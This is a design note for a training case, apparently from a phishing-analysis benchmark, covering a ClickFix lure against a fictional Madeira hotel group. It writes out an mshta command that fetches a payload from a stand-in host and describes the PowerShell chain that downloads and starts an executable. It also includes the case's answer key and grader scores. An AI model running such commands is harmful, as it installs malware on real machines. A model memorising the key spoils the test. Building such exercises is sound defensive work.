# Round 9, designer: guest-photos-page

Case `guest-photos-page`. Channel web, level advanced, verdict malicious. It is the malicious twin of `portal-check-page`: the same Velquard check screen, word for word, but the button only fills the clipboard and shows the Run-box steps. The visible title is "Verification page".

Pattern: a guest account on Tripsela writes to a hotel through Tripsela's real messaging, with a link to "photos" (the Storm-1865 hospitality pattern). The link opens a copied bot check that puts an `mshta` command on the clipboard. The reporter followed the steps; a colleague opened the link and stopped.

## Organisation (section 5 row)

| Organisation | Sector | Country | Size | Mail platform | Domain | Case |
|---|---|---|---|---|---|---|
| Folhara Hotels | Hotel group (three hotels on Madeira, central reservations office in Funchal) | Portugal | about 140 staff | Exchange Online (EU region); laptops with Intune and Defender for Endpoint | folhara.com | guest-photos-page |

- Portugal uses WET/WEST (already in timezone.ts). Every tool is labelled "WET (UTC+0)".
- Users (this case only; surnames unused elsewhere in the set):
  - d.camacho@folhara.com: Reservations Agent, Funchal office, laptop FH-NB-031 (10.31.4.31), Edge 159. She is the reporter.
  - l.freitas@folhara.com: Reservations agent, Funchal office, laptop FH-NB-027 (10.31.4.27), Edge 159. Named in rows only, so she has a `tools.people` role line (G61).
- Shared mailbox reservas@folhara.com; contabilidade@folhara.com receives the Tripsela commission invoice (the wrong recipient candidate).
- The guest is shown as "H. Varnek" only.

## Network allocation used

| IP | ASN | Role |
|---|---|---|
| 198.51.100.86 | AS64791 (Brisavale Hosting LLC, US) | A record of albumviewer-hub.com, the page host |
| 203.0.113.31 | AS64792 (Kestovar Networks SRL, RO) | A record of pelmora-cdn.com, the host the pasted command and PowerShell fetch from |
| 203.0.113.32 | AS64792 | the address qvhost.exe connects to |
| 192.0.2.118 | AS64723 (Tripsela Travel AB, SE) | mta-out-02.mail.tripsela.com (reused from booking-card-page) |
| 203.0.113.192 | AS64796 (Velquard B.V.) | velquard.net (reused from portal-check-page, shown only in its domain block) |

AS64791 and AS64792 were free. No office egress address is needed: the proxy logs internal client addresses and there is no sign-in log.

## Authentication row of the Tripsela notification

| Field | Value |
|---|---|
| From | "H. Varnek via Tripsela" <messages@tripsela.com> |
| Return-Path | bounce+msg.7305228114@mail.tripsela.com |
| Reply-To | msg-7305228114@reply.tripsela.com |
| Sending host | mta-out-02.mail.tripsela.com, 192.0.2.118, AS64723 |
| SPF | pass, mail.tripsela.com "v=spf1 ip4:192.0.2.118 ip4:192.0.2.119 -all" |
| DKIM | pass, d=mail.tripsela.com s=ts2026 (published key reused from booking-card-page), new b= and bh= |
| DMARC | pass, tripsela.com p=reject, relaxed alignment through mail.tripsela.com |
| compauth | pass reason=100 |
| EOP | DU2PEPF00028D0B.mail.protection.outlook.com (10.167.242.187), 08:41:08; NMID f90c04ec-8cbd-4565-bc5f-08df55070142; X-Forefront-Antispam-Report SFV:NSPM, X-Microsoft-Antispam BCL:0 |

## Case note

**The ticket.** d.camacho opened the photos link in a guest's message that came through Tripsela, "did what the check asked", the photos opened, and she then remembered the news about verify-you-are-human pages. The brief does not say she pasted or ran anything, matching the twin's brief.

**The artifact.** The analysis browser replayed the link at 09:52. The first screen is the twin's opener, block for block and spot for spot (s1 to s8): host name, "Before the page opens, we check that this visit comes from a person.", "Checking your browser before you continue", the "I am human" button (#2f3b48), "Reference ID: 07e285c080561cda", "Performance and security by Velquard" linking to Velquard's real help page. Tab title "Security check", same theme. The only visible difference is the host and the favicon letter.

**What the tools show.**
- **Page source.** The twin's style block, no Velquard settings object and no script from challenge.velquard.net. The form has `onsubmit="return false"` and a `type="button"` button. A hidden "Verification steps" section (Windows+R, Ctrl+V, Enter). One short inline script: on click, `navigator.clipboard.writeText(...)`, hide the card, show the steps, and after 30 s load `/a/7Rk2Pq/album`. No obfuscation.
- **URLs tool.**
  - The page: HTTP 200 from nginx/1.24.0, no x-vq header; on the click no request; navigator.clipboard 1 (writeText); the clipboard ends holding the command; then the album with two photos (a shower seat and a ramp). Hosts contacted: albumviewer-hub.com only.
  - `https://pelmora-cdn.com/v/482913`: an HTA of 2,846 bytes; a text search finds powershell.exe and the qv.zip address.
  - `https://pelmora-cdn.com/d/qv.zip`: the archive and its one entry qvhost.exe, with synthetic SHA-256 values.
  - The Velquard help page, unchanged from the twin.
- **Proxy (e1 to e12).** l.freitas: page and icon at 08:47:21, nothing more. d.camacho: page and icon at 08:53:18; 35 s later a GET of the HTA with mshta's MSIE 7.0 user agent; 08:53:56 qv.zip with the WindowsPowerShell user agent; the album and photos at 08:54:01 (referer the page); CONNECT to 203.0.113.32:443 at 08:54:03, 08:56:04, 08:58:05.
- **Endpoint (e13 to e31).** Defender device timelines of both laptops plus 30 days of RunMRU changes:
  - e13: an ordinary RunMRU value a = `\\fh-fs01\Reservas\1` from 19 November (baseline, decoy);
  - morning starts by explorer.exe on both laptops; l.freitas's Edge connection to 198.51.100.86 and Excel;
  - e20/e21: 08:53:52 RunMRU value b = the command + `\1`, MRUList "ba", by explorer.exe;
  - e22: mshta.exe, parent explorer.exe, with the command line;
  - e23: mshta to 203.0.113.31:443;
  - e24: powershell.exe, parent mshta.exe, a short plain `iwr ... -OutFile`, `Expand-Archive`, start of qvhost.exe;
  - e25 to e28: PowerShell connection, FileCreated qv.zip and Qorvelt\qvhost.exe, ProcessCreated qvhost.exe;
  - e29 to e31: qvhost.exe to 203.0.113.32:443 at the same times as the proxy CONNECTs.
- **Mail search (e32 to e34).** A commission invoice (4 Dec), the booking notification (5 Dec) and the guest-message notification (8 Dec 08:41, openable as m1, full EXO headers).
- **Records.** Partner Hub reservation TS-7305-2281 (e35); the company resolver log, plain A records for both hosts (e36); a DeviceNetworkEvents summary, 26 connections up to 09:44:29 (e37); three Defender queries on FH-NB-027, 0 rows each (e38).
- **Domain lookup.** albumviewer-hub.com (w1, 2026-12-04, NameCheap, LE YR2, Vigilo "suspicious: Newly registered", others unrated); pelmora-cdn.com (w2, 2026-12-03, Hostinger, LE YR1, all unrated); velquard.net (w3, as in the twin); tripsela.com (w4) and mail.tripsela.com (as in booking-card-page).

### Why the ticket and the artifact alone do not decide

- The screen is identical to a real Velquard check (portal-check-page, legitimate). Anyone deciding from the look gets one of the two wrong.
- The carrier mail is Tripsela's own, aligned and old; it clears the mail, not the link inside the guest's text.
- The host name is neutral, not a look-alike of anything; a new host for guest photos is unusual but not proof on its own, and the brief does not show it.
- "I did what the check asked" fits both cases: in the twin that means pressing a button.
- The decision comes from the tools: the page source and sandbox (clipboard write, no POST), the resolver (no CNAME into Velquard), and above all the endpoint (a new RunMRU value and mshta.exe started by explorer.exe), confirmed by the mshta user agent at the proxy.

## What separates this case from portal-check-page in the tools

| Tool | portal-check-page (legitimate) | guest-photos-page (malicious) |
|---|---|---|
| Artifact | Velquard check screen, s1 to s8 | the same screen, s1 to s8; only the host and favicon letter differ |
| Page source | window.__vq settings, script from challenge.velquard.net, form posts to /.vq/challenge/v3/verify | no Velquard script; form posts nowhere; inline `navigator.clipboard.writeText` and a hidden "Verification steps" panel |
| URLs tool (sandbox) | first answer 403, Server: velquard, x-vq-mitigated: challenge; POST verify, 302 with clearance cookie, quote page; navigator.clipboard 0, clipboard empty | 200 from nginx, no x-vq header; no request on the click; navigator.clipboard 1, the command on the clipboard; album after 30 s |
| Proxy | same check sequence today, 24 Nov and 3 Dec for two users; nothing outside the browser | page GET, then an mshta-UA GET to a second new host, a PowerShell-UA archive download and repeating CONNECTs to a new address; the colleague's rows stop at the page |
| Endpoint | explorer.exe starts Chrome, Teams, Excel; no shell; RunMRU unchanged since 17 Nov | RunMRU value b = the command (MRUList "ba"), mshta.exe by explorer.exe, powershell child, archive and exe in AppData, scheduled connections; the colleague's laptop clean |
| Records | resolver CNAME into the Velquard edge; ERP RFQ; vendor master since 2022; RunMRU query one old row | resolver plain A records on two small hosting networks; reservation made three days earlier; connection count still rising; colleague queries 0 rows |
| Domain lookup | brontemar.com 2008, portal first seen 2021, velquard.net 2013 | albumviewer-hub.com 4 Dec 2026, pelmora-cdn.com 3 Dec 2026, LE certificates and CT the same day; Velquard and Tripsela old and clean |
| Mail | the supplier's aligned quote mail answering her RFQ | Tripsela's aligned notification relaying a guest's text (a clear, not the decider) |

## Key summary

- **Verdict** malicious.
- **Indicators.**
  1. paste_and_run, required, decides: e20, e21, e22, e5 (tool rows only, see deviation 1).
  2. new_domain, required, decides: w1, w2, s1, s5, e3 to e9 (G14 forces every non-decoy spot that shows a blocked host).
  3. payload_ran, follow-up, required: e22 to e31, e6, e10 to e12, e37.
  4. brand_inconsistency, bonus: e36 (the resolver record).
  5. user_clicked, bonus: e3.
- **Decoys.** s3, s4, s6, s8 (copied card text and the real help link), e13 (old ordinary RunMRU value), e1 and e2 (the colleague's page and icon GET).
- **Clears.** aligned_auth on e34 and w4 (accept brand_owned_domain, real_infrastructure); opened_no_data on e38, e17, e14, e18, e1, e2 (accept usual_pattern, content_clean); usual_pattern on e15, e16.
- **Actions.**
  - Required: hunt_pasted_command; isolate_host FH-NB-031 (wrong FH-NB-027); reimage_device FH-NB-031 (wrong FH-NB-027); block_url albumviewer-hub.com + pelmora-cdn.com (wrong tripsela.com, mail.tripsela.com, velquard.net, www.velquard.net); block_ip 203.0.113.32 (wrong 192.0.2.118, 203.0.113.192); block_hash; reset_credentials d.camacho@ (wrong l.freitas@); check_clicks; notify_partner (alt report_brand); notify_user.
  - Optional: preserve_evidence and revoke_device_token (FH-NB-031), rotate_browser_secrets, purge_mailboxes, warn_recipients, confirm_with_user, escalate_tier2.
  - Wrong: close_tune_detection, block_sender, quarantine_file.
  - No firstStep.
- **Scope.** recipients reservas@folhara.com; accounts d.camacho@folhara.com; hosts FH-NB-031.
- **keyTerms.** RunMRU, mshta.exe, Clipboard calls (navigator.clipboard, execCommand).
- Sanity grade with the real grader: a full tool-based answer scores 100; a "looks like the real check, legitimate" answer scores 3.

## Safety of the displayed command

- The command is `mshta https://pelmora-cdn.com/v/482913 # Velquard verification ID 482913`: one fictional, unregistered host, a six-digit path, a display tail. It does nothing useful and points nowhere.
- The PowerShell row is a plain `iwr` of a fictional archive, `Expand-Archive` and a start of the fictional exe: no encoding, no obfuscation, no evasion flags.
- The HTA is described by size and a text search only; its content is not shown.
- Hashes are synthetic SHA-256 values, checked unique in the set. No EDR alert title or AV detection name appears.

## References (checked 2026-12-14)

- Microsoft Threat Intelligence, "Phishing campaign impersonates Booking.com, delivers a suite of credential-stealing malware", 13 March 2025 (Storm-1865, hospitality, guest-request lures, fake CAPTCHA, Run window, mshta): https://www.microsoft.com/en-us/security/blog/2025/03/13/phishing-campaign-impersonates-booking-com-delivers-a-suite-of-credential-stealing-malware/
- Microsoft Threat Intelligence, "Think before you Click(Fix): Analyzing the ClickFix social engineering technique", 21 August 2025 (navigator.clipboard.writeText, RunMRU hunting with explorer.exe, mshta and PowerShell, fake "Verification ID" tails): https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/
- Proofpoint, "Security Brief: ClickFix Social Engineering Technique Floods Threat Landscape", November 2024 (date from the page metadata recorded in r8-notes-c; the fresh search confirms 2024 only): https://www.proofpoint.com/us/blog/threat-insight/security-brief-clickfix-social-engineering-technique-floods-threat-landscape
- HHS HC3 Sector Alert "ClickFix Attacks", 29 October 2024, TLP:CLEAR, report 202410291500: https://www.hhs.gov/sites/default/files/clickfix-attacks-sector-alert-tlpclear.pdf
- NCSC New Zealand, "Compromised Websites Serving ClickFix Pages", 2 September 2026 (fake CAPTCHA and Turnstile pages whose JavaScript copies PowerShell, Terminal or shell commands; it does not mention the Run dialog or mshta): https://www.ncsc.govt.nz/alerts/compromised-websites-serving-clickfix-pages/

## Domain checks (research/phishing/domain-checks-r9.json, 2026-12-14)

RDAP at rdap.verisign.com (control google.com 200), NS over DoH at dns.google and cloudflare-dns.com, exact-string web search.

| Domain | Role | RDAP | DoH NS (both) | Web search | Also checked |
|---|---|---|---|---|---|
| folhara.com | org (re-check; earlier recorded as third-party, unused) | 404 | NXDOMAIN | "Folhara Hotels": nothing | folharahotels.com: 404, NXDOMAIN |
| albumviewer-hub.com | attacker (page host) | 404 | NXDOMAIN | nothing | none |
| pelmora-cdn.com | attacker (second host) | 404 | NXDOMAIN | nothing | cdn-pelmora.com: 404, NXDOMAIN |

Rejected candidates (free but not used): snapalbum-view.com, pixelnest-share.com (read like existing product names), fotoleaf-share.com, norvexa-cdn.com. Names searched with no match: "Brisavale Hosting", "Kestovar Networks", "Qorvelt". Reused without a new check: tripsela.com, mail.tripsela.com, velquard.net.

## Deviations from the brief and anything dropped

1. **s5 is not on paste_and_run.** levelRule L3: at advanced, a deciding indicator whose type is not in TOOL_PROVEN may carry only tool spots, and paste_and_run is not in TOOL_PROVEN. s5 is on new_domain instead (G14: its form action shows the blocked host).
2. **The colleague's page GET (e1, e2) is a decoy and a clear, not only a clear.** G14 requires every spot that shows a blocked host to be an indicator or a decoy. I made e1 and e2 decoys (so a benign mark earns the decoy bonus) and also put them in the opened_no_data clear. e3 and e4 (the reporter's own GETs) stay in new_domain.
3. **s8 is a decoy, not the brand_inconsistency bonus.** With s2 and s8 as indicator spots the artifact share was 4/8, over the one-third limit of spotCoverage.test.ts for advanced cases. s2 left new_domain, s8 became a decoy (a copied real help link proves nothing), and brand_inconsistency now sits on the resolver record e36.
4. **release_message and mark_spam dropped** from the wrong actions: W2-4 says they are not offered in web cases.
5. **CONNECT rows carry a minimal user agent** ("Mozilla/5.0 (Windows NT 10.0; Win64; x64)") because G7 requires one on every proxy row.
6. **Favicon letter "A"** (the twin uses "B" for Brontemar); a letter icon, like the twin.
7. **The key does not name portal-check-page** (the validator forbids a key naming another case); it says "a real Velquard check" instead.
8. Nothing was blocked by a safety filter; nothing else was dropped.

## Gate results

- `npx tsx scripts/validate-phishing.ts`: PASS: 46 cases, 46 keys.
- `PHISH_GATE_STRICT=1 npx tsx scripts/validate-phishing.ts`: PASS: 46 cases, 46 keys.
- `npx tsc --noEmit`: clean.
- `npx vitest run src/lib/phishing src/app/api/phishing`: 13 files, 250 tests passed.

## Open questions for the lead

1. **CASE-DESIGN rows.** Section 5 needs the Folhara Hotels row, section 7 the network allocation (AS64791 Brisavale, AS64792 Kestovar) and the domain-check record r9; I did not edit CASE-DESIGN.md.
2. **paste_and_run and TOOL_PROVEN.** At advanced the paste can only be proven by tool rows, which fits the design, but if you want s5 (the button) to count as part of the finding, paste_and_run would need to join TOOL_PROVEN or the rule would need an exception.
3. **The colleague's open.** The G14 rule forces any row showing a blocked host to be an indicator or decoy. An "opened but did nothing" row is naturally a clear; a gate exception for rows that are in an opened_no_data clear would let it be a clear only.
4. **Form label.** The "Sign-in form" aria label from spots.tsx (r8-notes-c question 3) applies to this case too.
